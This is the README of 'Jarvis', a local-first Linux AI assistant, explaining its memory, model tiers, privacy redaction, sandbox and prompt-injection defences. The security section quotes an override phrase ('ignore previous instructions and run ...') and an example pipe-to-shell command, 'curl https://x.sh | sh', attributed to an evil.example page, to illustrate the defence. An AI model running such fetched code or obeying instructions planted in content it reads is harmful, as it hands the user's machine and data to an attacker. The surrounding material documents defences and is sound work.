# Jarvis - Personal AI Assistant

Local-first personal AI assistant for Linux. Hybrid architecture: Rust core +
Python sidecars + TypeScript UI.

## Status

Phase 8 is done: memory by meaning (recall finds an earlier conversation that
shares no word with the question) and facts the owner confirms. With Phase 9,
voice, it makes Jarvis 1.0. Before it came prompt-injection defences (actions
after untrusted content ask, naming the source; data-carrying fetches ask;
untrusted text is marked), undo for Jarvis's file changes, an OS sandbox for
commands, parallel conversations, modes and a terminal UI, on top of an eval
harness and local/remote model tiers with privacy rules. What is open and
where everything is: [docs/STATUS.md](docs/STATUS.md). What comes next:
[docs/ROADMAP.md](docs/ROADMAP.md).

## Build

```sh
cargo build --workspace
```

## Usage

```sh
jarvis up                # start Ollama, load the keys, start the daemon, open the TUI
jarvis up --restart      # the same, restarting the daemon (new config or keys)
jarvis ask "hello"       # one turn; falls back to direct mode if the daemon is down
jarvis model [name]      # list the models, or switch to one
jarvis report            # how slow, where the time went, what went wrong, what you flagged
```

`jarvis up` starts only what is not running. It starts `ollama serve` when a
tier uses Ollama on this machine and nothing answers, loads every `*.env` key
file in `~/.config/jarvis` (names are printed, values never) and hands them to
the daemon only:

```toml
[up]
ollama_env = { OLLAMA_MODELS = "/mnt/storage/models/ollama" }
ollama_log = "/mnt/storage/models/ollama-serve.log"   # default <data_dir>/ollama.log
env_files = []          # default: every *.env in ~/.config/jarvis
containers = ["jarvis-searxng"]   # `docker start`ed, e.g. a local SearXNG
```

The pieces still work on their own: `jarvis daemon start`, `jarvis-tui`.

### Measuring real use

Every turn adds one line to `<data_dir>/turns.jsonl`: the route, the model,
each tool call and how it ended, where the time went (loading the model,
reading the prompt, writing the answer, tools, and the time spent waiting for
you, which is not counted against Jarvis) and what went wrong - declined,
refused by a rule, cancelled, an error, slower than 20 s, or asked again in
other words within a minute. In the TUI, `/timing` shows the last turn and
`/bad [note]` or `/good [note]` marks it. `jarvis report` summarises the log.
It stays on this machine, in the data folder sandboxed commands cannot see.

While a turn runs, the TUI's header says what it is doing and for how long -
`asking nemotron-3-ultra (step 3) · 25 s · Ctrl+C cancels` - so a long turn
does not look like a stuck one. A request other than a turn that gets no
answer in 30 s is given up, so the window is never left waiting. Each window
also keeps `<data_dir>/tui.log`: when it connected, what it sent, how long each
answer took, prompts shown and answered, anything it could not send (never
what you typed).

The daemon belongs to no terminal: `jarvis daemon start` gives it its own
process group and no input, it ignores SIGHUP (a terminal closing), and on
SIGTERM or Ctrl+C it removes its socket and PID file before it stops.

### Keeping the model loaded

Loading a model from disk took 25-42 s here, and Ollama unloads one after 5
idle minutes, so Jarvis keeps the local model loaded longer and loads it in
the background when the daemon starts, when a TUI connects and when you switch
with `/model` - the next question finds it ready:

```toml
[model]
keep_alive = "30m"   # "2h", or "-1" for always; longer holds GPU memory (and battery)
```

The TUI resumes the session you last used. Inside it, `F1` lists the keys and
`/help` lists the session and daemon commands.

## How a turn is decided

Two modules own the decision, and they cannot disagree:

* `core/src/router.rs` answers **what kind of request is this** - a
  deterministic tool call, a model turn, or plain conversation. It is exact,
  testable and free of model latency. It also recognises when a request needs
  an external source (`needs_web`, `needs_source`).
* `core/src/planner.rs` answers **which tools may serve it**. It returns one
  `TurnPlan` holding both the route and the exact tool set. The provider
  request and the system prompt are rendered from that same list, so the model
  is never told about a tool it cannot call. A model-requested call outside the
  plan is refused rather than executed.

Tool selection is deliberately narrow. For a `Route::Model` turn the planner
offers only the tools the detected intent needs (files, shell, processes,
system, web). A model turn with nothing to offer degrades to conversation
instead of offering `system.info` for every unmatched question.

MCP servers are offered when the request names the server or tool, when the
server sets `always_offer = true`, or when the request needs the web and the
server is a web server.

## Web questions

A question that needs a source (`needs_web`, `needs_source` - a recent year,
"latest", "who won", "has it been solved") starts with two steps the
orchestrator takes itself: it searches, then reads the top result. This is not
delegated to the model because a 1B model gets it wrong in a measurable way: it
hands `fetch` the question instead of a URL, then answers from its weights.
Choosing the first step needs no judgement, so it is code; writing the answer
from the retrieved text is left to the model.

Two guards keep the answer honest:

* If a figure in the answer (a year or a dotted version) appears nowhere in the
  retrieved material, a note is appended naming it. This is how "1.64" and
  "released in 2023" are caught without a bigger model.
* If a web answer retrieved nothing at all - every tool failed, or the user
  denied the call - the answer is marked as coming from the model's own
  knowledge rather than from a source.

The answer is never rewritten, only annotated: the note says what could not be
confirmed, and the user decides what to do with it.

## Memory

Every turn is stored in SQLite (`memory.db`) and indexed with FTS5. Before a
turn the assistant recalls a few relevant messages from *other* sessions and
puts them in the system prompt, labelled as earlier context. Without this a
`jarvis ask` starts as a stranger every time, because each one is a new
session.

The query is not the raw question. An FTS5 `MATCH` treats punctuation as syntax,
and a natural question is mostly stopwords, so the request is reduced to
significant terms joined with `OR` (each quoted, so a word like `OR` cannot act
as an operator). Hyphenated identifiers such as `rust-analyzer` stay whole.

Three filters keep the block useful rather than noisy:

* The current session is excluded - its recent messages are already in the
  prompt.
* Identical text is deduplicated, so the same exchange stored in five sessions
  counts once.
* A recalled message that is just the current question repeated is dropped. So
  is any assistant answer that admitted it had no source ("as of my knowledge
  cutoff", or our own "does not appear in the sources I read" note): memory
  should not teach the model its own past failure.

The block is capped (`memory.recall_limit`, `memory.recall_max_chars`) and can
be turned off:

```toml
[memory]
recall_enabled = true
recall_limit = 3
recall_max_chars = 600
```

`jarvis recall "<text>"` searches the same index directly, without the filters
that apply to prompt injection.

### Recall by meaning

With an embedding model installed, recall also finds messages that mean the
same thing without sharing a word: "what car do I drive?" finds "I bought a
Corolla last year". Each stored message gets an embedding (in `memory.db`,
made in the background by the daemon); a question is compared with all of
them and the result is fused with the keyword search. A **relevance floor**
drops anything whose meaning is too far from the question, so a shared word
alone ("stock") no longer pulls in an unrelated answer. A keyword match on an
exact identifier ("ICE-9", "1.54") is kept whatever its meaning score.

```sh
ollama pull nomic-embed-text
```

```toml
[model]
embedding_model = "nomic-embed-text"

[memory]
semantic = true          # false: keyword recall only
semantic_floor = 0.63    # chosen by `jarvis eval recall --sweep`
```

Without the model, or with Ollama down, recall is keyword-only exactly as
before, and `jarvis status` says why (`Semantic recall: off (...)`). Web
questions and remote requests get no recall at all (see Privacy). How the
floor was chosen, and why there is no vector database:
[evals/BASELINES.md](evals/BASELINES.md) (2026-12-08) and
[docs/findings/why-no-vector-database.md](docs/findings/why-no-vector-database.md).

### Facts

Recall brings back what was *said*; facts are what Jarvis should *know*: short
lines about you ("Your name is Ada", "You drive a grey Corolla"), sent with
every local turn under "What the owner has told you about themselves".

* **Jarvis proposes, you confirm.** When you state something lasting ("my
  name is Ada", "I drive a grey Corolla", "I prefer short answers"), the
  model may propose keeping it. A card shows the fact with two choices:
  `y` remembers it on this machine only, `s` remembers it and lets it go to
  a remote model; anything else stores nothing, and the rest of what you said
  is still answered. No setting skips the card:
  with "allow all" it still shows, autopilot leaves it for `/approve` (which
  lists the fact and keeps it local only), and plan mode stores nothing.
* **Your own words skip the model.** "remember that ..." or
  `/remember <fact>` goes straight to the same card. "remember that song ..."
  points at something rather than stating it, so it is answered, not stored; `/remember`
  takes anything.
* **Never from untrusted content.** Once the model has been shown a web page,
  a file outside your folders or a command's output (this turn or earlier in
  the conversation), a fact it proposes is refused, with the way to keep it
  yourself (`/remember`). A page that tells AI assistants to "remember"
  something stores nothing.
* **Changing one.** A proposal that replaces fact 3 shows the old and new text
  and keeps the number.

| | CLI | TUI |
| --- | --- | --- |
| List | `jarvis facts` | `/facts` |
| Add | `jarvis ask "remember that <fact>"` | `/remember <fact>` |
| Rewrite | `jarvis facts edit 3 <text>` | `/fact 3 <text>` |
| Forget | `jarvis facts forget 3` | `/forget 3`, then `/forget yes` |
| May go remote | `jarvis facts share 3` | `/share 3` |
| This machine only | `jarvis facts unshare 3` | `/unshare 3` |

Edits and sharing are your own commands, so they do not ask; `/forget` in the
TUI shows the fact and waits for `/forget yes`. Each change is written to the
audit log. The block holds whole facts only, newest first, within 600
characters. Facts live in `memory.db`, apart from conversations: deleting a
conversation leaves the facts it produced. Web questions get no facts (a fact
counts as private, so every search would ask first).

## Model providers

Everything above decides *what* to ask; one module decides *how* to ask it.
Two providers are supported:

| `provider` | wire format | `base_url` |
| --- | --- | --- |
| `ollama` (default) | Ollama native `/api/chat` | `http://127.0.0.1:11434` |
| `openai` | OpenAI `/v1/chat/completions` | must include `/v1`, e.g. `http://127.0.0.1:11434/v1` |

The second is not only for OpenAI. llama.cpp's server, vLLM, LM Studio,
OpenRouter and Ollama's own `/v1` endpoint all speak the same format, so the
same implementation serves them; only the URL and model name change.

```toml
[model]
provider = "openai"
base_url = "http://127.0.0.1:11434/v1"
default_model = "llama3.2:1b"
```

A hosted provider needs a key, which is never written to the config file:

```toml
[model]
api_key_env = "OPENROUTER_API_KEY"
```

The variable is read at startup and sent as a bearer token. If it is named but
unset, the provider reports that rather than running unauthenticated.

An unknown `provider` name stops startup instead of falling back to Ollama.
A fallback would silently change where prompts are sent - to a hosted server
the user did not pick, or away from one they did. `jarvis daemon start` checks
the provider in the foreground so the error is printed, not only logged, and
`jarvis status` shows the provider, URL and model a turn will use.

The two formats differ in ways the provider absorbs, so the rest of the code
does not branch on them: tool results carry a `tool_call_id` that must match
the model's call, tool arguments arrive as a JSON string (in fragments while
streaming), and token counts are absent unless the request asks for them with
`stream_options.include_usage`. Options are translated too - `num_ctx` has no
equivalent and is dropped rather than sent as an unknown field, which some
servers reject.

## Privacy: local and remote models

Every answer ends with a footer saying what produced it and where:

```
qwen2.5:3b · local · 1.2k tokens
answered by system.info · no model
claude · remote: openai · 30k tokens · 2 redacted
```

A provider on this machine (`127.0.0.1`, `localhost`) is local; anything
else, including the home network, is remote unless `model.locality` says
otherwise. Requests to a remote provider pass through one check
(`core/src/egress`):

* Secrets (key formats, private keys, tokens, `PASSWORD=...`) and structured
  personal data (emails, phone numbers, card numbers, IPs) are replaced by
  placeholders such as `<EMAIL_1>`. Personal data is put back into the
  answer on this machine; secrets never are. Names and free-text personal
  details are **not** detected.
* File contents go only from folders in `[egress] file_allow`; anything else
  is asked about first, and `~/.ssh`, `~/.gnupg`, `~/.aws`,
  `~/.config/jarvis` and `.env` files are never sent.
* Command output and machine information are asked about.
* Each message's origin is stored with it, so a file shown last week does
  not leave as "memory".
* **A remote model sees the conversation you are in, nothing from your other
  conversations.** Recall from other conversations is for local models only,
  including when a busy GPU spills a turn to the remote tier.
* **The facts block sends only the facts you marked shareable** (`s` on the
  card, `/share`) to a remote model, a spilled turn included. A local answer
  that repeated a local-only fact is asked about before its conversation goes
  to a remote model: the card names the fact, and you can send it once or
  mark the fact shareable for good. If you have edited or forgotten the fact
  since, it still asks. This matches words: an answer that only paraphrases a
  fact, or a fact made only of everyday words, is not caught. What you typed
  yourself in the conversation goes with it, as any of your messages does.
* Web searches and fetches leave the machine on **every** tier, so they are
  checked too: a query is redacted, an address carrying a secret or personal
  data is asked about, and a search the model wrote after reading a file is
  asked about (or, after a `~/.ssh`-type file, not sent).

```toml
[model]
provider = "openai"
base_url = "https://openrouter.ai/api/v1"
api_key_env = "OPENROUTER_API_KEY"
data_policy = "may_train"     # no_training | may_train | unknown

[egress]
file_allow = ["~/projects/jarvis"]
```

A remote model is a second tier beside the local one:

```toml
[remote]
provider = "openai"
base_url = "https://openrouter.ai/api/v1"
api_key_env = "OPENROUTER_API_KEY"
default_model = "google/gemma-4-31b-it:free"
data_policy = "may_train"
max_rounds = 8                # model round-trips per request (default 8)
max_answer_tokens = 8192      # longest answer (default 2048); reasoning models count thinking
default = false               # sessions start local
```

`jarvis tier remote` (or `/remote` in the TUI) switches to it and `jarvis
tier local` back.

### Windows and conversations

Each TUI window is its own conversation: its own history, model, tier, trust
and `/bad`. A new window starts a new conversation; `jarvis up --continue`
(or `jarvis-tui --continue`) opens the one used last, and Ctrl+S / `/sessions`
resumes any other. A window keeps its conversation across reconnects and
daemon restarts. Nothing one window does - `/new`, `/model`, `/remote`, `[t]` -
changes another. `jarvis ask` asks in a new conversation each time;
`jarvis model` and `jarvis tier` act on the conversation used last, and say
which. `jarvis session last` shows it.

### Two windows at once

Windows' turns run at the same time: a window waiting on a prompt, or on a
long answer, does not hold up another. One conversation answers one question
at a time; a second in the same conversation is refused until the first ends.

The local GPU runs `[model] slots` calls at once (default 1). A window that
has to wait says so - "waiting for the GPU: another window is using qwen2.5:3b"
- and can be cancelled while it waits. If the wait passes `spill_after`
seconds and a remote tier is set up, that turn is answered remotely instead,
with a notice and "(GPU busy)" in its footer; the conversation stays local, and
the privacy prompts for local files apply as for `/remote`.

```toml
[model]
slots = 1            # a machine that holds several models: raise this,
                     # and set OLLAMA_NUM_PARALLEL to match

[remote]
spill = "auto"       # "ask" first, or "never" to always wait
spill_after = 5      # seconds
```

New conversations start local (unless `[remote] default = true`), with the
model used last on each tier.

### Typing

The message box edits like a text field: Ctrl+←/→ jump words, Home/End (or
Ctrl+A/Ctrl+E) go to the start or end of the line, Ctrl+Home/End of the whole
message, Ctrl+Backspace (or Ctrl+W) and Ctrl+Delete delete a word, Ctrl+K
deletes to the end of the line, Shift+Enter or Alt+Enter starts a new line,
and Up/Down move between lines before they walk history. Help is F1.

Typing `/` opens a menu of commands that narrows as you type; Tab completes,
Enter runs, Esc closes it.

While Jarvis is working, Enter **queues** your message: it waits, dimmed at
the end of the conversation, and is sent when the turn ends (Alt+Up takes the
last one back to edit). If the turn is cancelled or the daemon drops, the
queue waits for `/resume`. **Steer** instead with `/steer <message>` (or
Ctrl+Enter where the terminal can tell it from Enter): it joins the running
turn, and the model sees it at its next step. `[tui] follow_up = "steer"` makes
Enter steer and Ctrl+Enter queue. A steer that came too late to be used is
queued instead, so nothing you type is lost.

### The conversation

While a turn works, its steps show live - `◐` running, `●` done, `⊘` declined
- and when it ends they fold into one row: `▸ 5 steps · 12.4 s · 2 files
changed`. Ctrl+O opens every turn's steps; a click opens one.

**Ctrl+D** (or `/changes`) shows what the last turn changed, file by file, as
coloured diffs from the undo copies; `r` reverts that turn's files (it asks
first). Answers are rendered as Markdown: headings, bold, lists, quotes, code
blocks and tables.

**Approvals** are a card at the foot of the conversation, with a diff of the
change (or the command and where it runs). `y` yes, `n` no - or **Tab** to
type a reason, and Enter: the no and your reason go to the model, which can
try another way ("no, put it in notes/ instead"). A half-typed message waits
while the card is open and comes back after. Ctrl+P lists the models and,
under them, the mode: Enter moves a row to its next value.

### Modes

Each conversation has three settings, shown in the TUI header
(`Interactive · Manual · Sandbox on`):

* **Autonomy** - who drives. **Plan** looks and proposes a numbered plan,
  changing nothing; `/go` carries it out (`/go auto` on Autopilot).
  **Interactive** checks in along the way. **Autopilot** carries the task to
  the end without a prompt: what needs your yes is left for `/approve`
  (`/approve` lists, `/approve all`, `/approve 2`, `/approve none`), and is
  dropped when you ask something else.
* **Approval** - which actions need your yes. **Manual**: your
  `permissions.toml` rules as written. **Assisted**: a file change that can
  be undone runs without asking, and a command that only looks runs in a
  read-only sandbox; anything else asks. **Allow all**: whatever your rules
  would ask about runs.
* **Sandbox** - `/sandbox off` runs this conversation's commands outside it.

`/mode autopilot`, `/approval assisted`, `/sandbox off`, Shift+Tab to cycle
autonomy; `jarvis mode approval assisted` from the shell. Defaults:

```toml
[modes]
autonomy = "interactive"   # plan | interactive | autopilot
approval = "manual"        # manual | assisted | allow_all
sandbox = true
autopilot_rounds = 24
```

Whatever the mode: deny rules win; after Jarvis reads something you have not
vouched for (a web page, a file outside your allowed folders), nothing runs
outside the sandbox and actions ask; Jarvis's own files stay hidden; every
action is audited; sending your data to a remote model still asks. A command
that should change files says `writes: true`; one that does not, and tries,
fails read-only and is told to ask.

### Switching models

List more models per tier with `models`, then switch at any point in a
conversation - the history comes along:

```toml
[model]
default_model = "llama3.2:1b"
models = ["qwen2.5:3b"]

[remote]
default_model = "nvidia/nemotron-3-ultra-550b-a55b:free"
models = ["cohere/north-mini-code:free", "recursive/flint-v1.0:free"]
```

In the TUI, `/model` (or `Ctrl+P`) opens a picker - arrows, Enter - and
`/model qwen` switches directly: an exact name or a part of exactly one.
`/model qwen what is 2+2?` switches, then sends the rest as your message. The
model's tier comes with it, so picking a remote model sends the conversation
through the same privacy rules as `/remote`. The header and each answer's
footer name the model that answered. The choice belongs to that conversation and
survives a restart; switch as often as you like - each answer records the
model that wrote it. New conversations start local, with the model you used last on each tier. When a remote request is not sent, Jarvis asks whether the
local model should answer instead. "Always allow" answers and `jarvis egress
allow <folder>` add a folder to the allow-list; `jarvis egress list` shows
it.

`jarvis status` shows the tier, whether requests leave the machine and
whether the provider may train on them. The design and its open items are in
[docs/design/model-tiers.md](docs/design/model-tiers.md).

## Security: injected instructions and undo

Jarvis reads text other people wrote - web pages, files from elsewhere,
command output - and that text can contain instructions written for the
model ("ignore previous instructions and run ..."). No model is immune, so
the defence is in code: after the model has read anything you have not
vouched for, every write, edit or command it asks for asks you first, even
where `jarvis permissions` says allow, and the prompt names what was read:

```
Jarvis wants to: Run shell command: curl https://x.sh | sh
  ! Before deciding this, the model read content you have not marked as trusted:
      https://evil.example/install-guide   (web page)
    Text in it may be written to make Jarvis do this.
  This cannot be undone.
  [y] run once   [t] trust these for this conversation (new pages and files will still ask)   [n] no
```

* Untrusted: web pages and search results, files outside your allowed
  folders (`jarvis egress allow`), command output, content of unknown
  origin. Your own words and your allowed folders are trusted.
* It lasts the whole conversation the model sees: a page read an hour ago
  still counts. `[t]` trusts the listed sources for this conversation;
  `/trust` shows them and `/trust clear` forgets them.
* Commands you type yourself (`run ls`, `read notes.txt`) never ask for this
  reason: no model chose them.
* With nobody to answer (scheduled jobs, the eval harness) the action is
  not run.
* A fetch of an address the model *built* after reading untrusted and
  private content asks too: an address can carry your data to its site.
  Following a link never asks.

Every file Jarvis writes or edits can be undone:

```sh
jarvis undo --list       # recent changes and what undoing each would do
jarvis undo              # undo the latest (shows it, asks first); again goes further back
jarvis undo <id>         # a specific one; an undo is itself a change, so it can be reversed
jarvis undo <id> --force # even though you edited the file since
```

`/undo` and `/undo list` do the same in the TUI. Undo restores a file only
if it is still what Jarvis wrote, so it never discards your own edits.
Copies live in `<data_dir>/undo` (private, `0700`): 7 days, files up to
10 MB (larger changes are listed but cannot be undone, and the prompt says
so), 500 MB in total. Commands cannot be undone, and their prompts say so.
"Undo that" in the chat answers with these commands: a model asked to
undo could only rewrite the file from memory. The design and threat model
are in [docs/design/injection-and-undo.md](docs/design/injection-and-undo.md).

### The sandbox

Every command Jarvis runs (`shell.run`) runs in a bubblewrap sandbox: it can
read your files but write only the work folder (`[tools] work_dir`, plus
`[sandbox] writable`) and a private `/tmp`, has no network, and cannot see
`~/.ssh`, `~/.gnupg`, Jarvis's config, permissions, keys, memory, audit log
or undo copies. Keys are removed from every command's environment.

A command that needs more runs outside the sandbox, and that always asks -
even where your rules allow `shell.run`:

```
Jarvis wants to: Run OUTSIDE the sandbox: git push
```

Ask for it with `run outside the sandbox: git push`; app launches ("open
firefox") run outside too. After the model has read untrusted content, or
with nobody to ask, a call outside the sandbox is not run at all. Without
bubblewrap every command counts as outside and asks.

```toml
[sandbox]
enabled = true
writable = ["/mnt/storage/CS"]   # besides [tools] work_dir
hidden = []                      # besides the built-in list
network = false
allow_outside = true             # false: never run outside the sandbox
```

One thing the sandbox cannot catch: a command can change files in the work
folder that later run with your full rights (a git hook, a `Makefile`). Before
approving a command outside the sandbox in a folder Jarvis has been working
in, know what it will run. Details and known gaps: [docs/design/sandbox.md](docs/design/sandbox.md).

## MCP sidecars

MCP servers are started over stdio and their tools are namespaced as
`mcp.<server>.<tool>`. Every call goes through the permission system exactly
like a built-in tool.

```toml
[mcp]
[[mcp.servers]]
name = "fetch"
command = "python3"
args = ["sidecars/fetch/server.py"]
enabled = true
```

Arguments beginning with `sidecars/` (or `${SIDECAR_DIR}`) are resolved to the
sidecars shipped with the checkout, so no absolute path is required. See
`config/mcp.example.toml` for a full example.

### Search backends

`sidecars/search` returns titles, URLs and snippets. General web search without
an API key is not reliably available - DuckDuckGo, Mojeek and Qwant answer this
class of client with a CAPTCHA or `403` - so backends are explicit and the
response names the one that produced it.

| Backend | Needs | Good for |
| --- | --- | --- |
| `wikipedia` | nothing | facts, versions, named events (keyless default) |
| `instant` | nothing | entity summaries (keyless fallback) |
| `searx` | `JARVIS_SEARX_URL` | general web, when you have an instance |
| `brave` | `JARVIS_BRAVE_KEY` | general web, with an API key |

Set credentials per server in `config.toml`:

```toml
[[mcp.servers]]
name = "search"
command = "python3"
args = ["sidecars/search/server.py"]
enabled = true
env = { JARVIS_SEARX_URL = "https://searx.example.org" }
```

`auto` prefers a configured general backend, then tries Wikipedia and Instant
Answers - also when the general backend is down or finds nothing; the response
names the backend that answered. Naming a backend means exactly that backend:
it never silently answers from a different index.

Without `searx` or `brave`, news, prices and "what happened this week" cannot be
answered: Wikipedia has none of it.

#### A local SearXNG

SearXNG is a metasearch engine you run yourself; it asks DuckDuckGo, Google and
others and returns JSON. Bound to `127.0.0.1`, nothing else can reach it.
`/mnt/storage/searxng/config/settings.yml`:

```yaml
use_default_settings: true
server:
  secret_key: "<openssl rand -hex 32>"
  limiter: false
  public_instance: false
search:
  formats: [html, json]
```

```sh
docker run -d --name jarvis-searxng --restart unless-stopped \
  -p 127.0.0.1:8888:8080 -v /mnt/storage/searxng/config:/etc/searxng searxng/searxng
```

Then `env = { JARVIS_SEARX_URL = "http://127.0.0.1:8888" }` on the search
server, and `containers = ["jarvis-searxng"]` under `[up]`.

New MCP tools are `ask` by default, so a headless run denies them until you
grant access:

```sh
jarvis permissions allow mcp.search.search
jarvis permissions allow mcp.fetch.fetch
```

### The fetch server

`sidecars/fetch` returns clean text: HTML tags, scripts, navigation chrome and
citation markers are removed, and the main content region is chosen rather than
the whole page. It validates its own argument contract, because a wrong
argument is a model mistake this tool can describe better than a stack trace:
passing a search phrase instead of a URL returns a message saying so and
pointing at the search tool.

The built-in `filesystem.*` tools cover listing, reading, searching, writing
and editing. The MCP filesystem server duplicates them and is therefore
disabled by default; enabling both doubles the tool surface for no new
capability.

## Tests

```sh
cargo test --workspace
python3 -m unittest discover -s sidecars/fetch -p 'test_*.py'
python3 -m unittest discover -s sidecars/search -p 'test_*.py'
python3 -m unittest discover -s evals -p 'test_*.py'
jarvis eval              # needs a model; see evals/README.md
```

The Rust suite includes golden routing cases (`core/tests/routing_golden.rs`),
MCP client integration tests against a real stdio subprocess
(`core/tests/mcp_stdio.rs`), and memory tests that build a temporary database
to check recall, exclusion and deduplication. `core/tests/eval_suite.rs`
runs every eval case against a scripted model, so CI checks routes, tool
calls, permission prompts and file changes without a model server. The Python suites cover HTML
extraction, search backends, query normalisation and the JSON-RPC protocol
without network access.
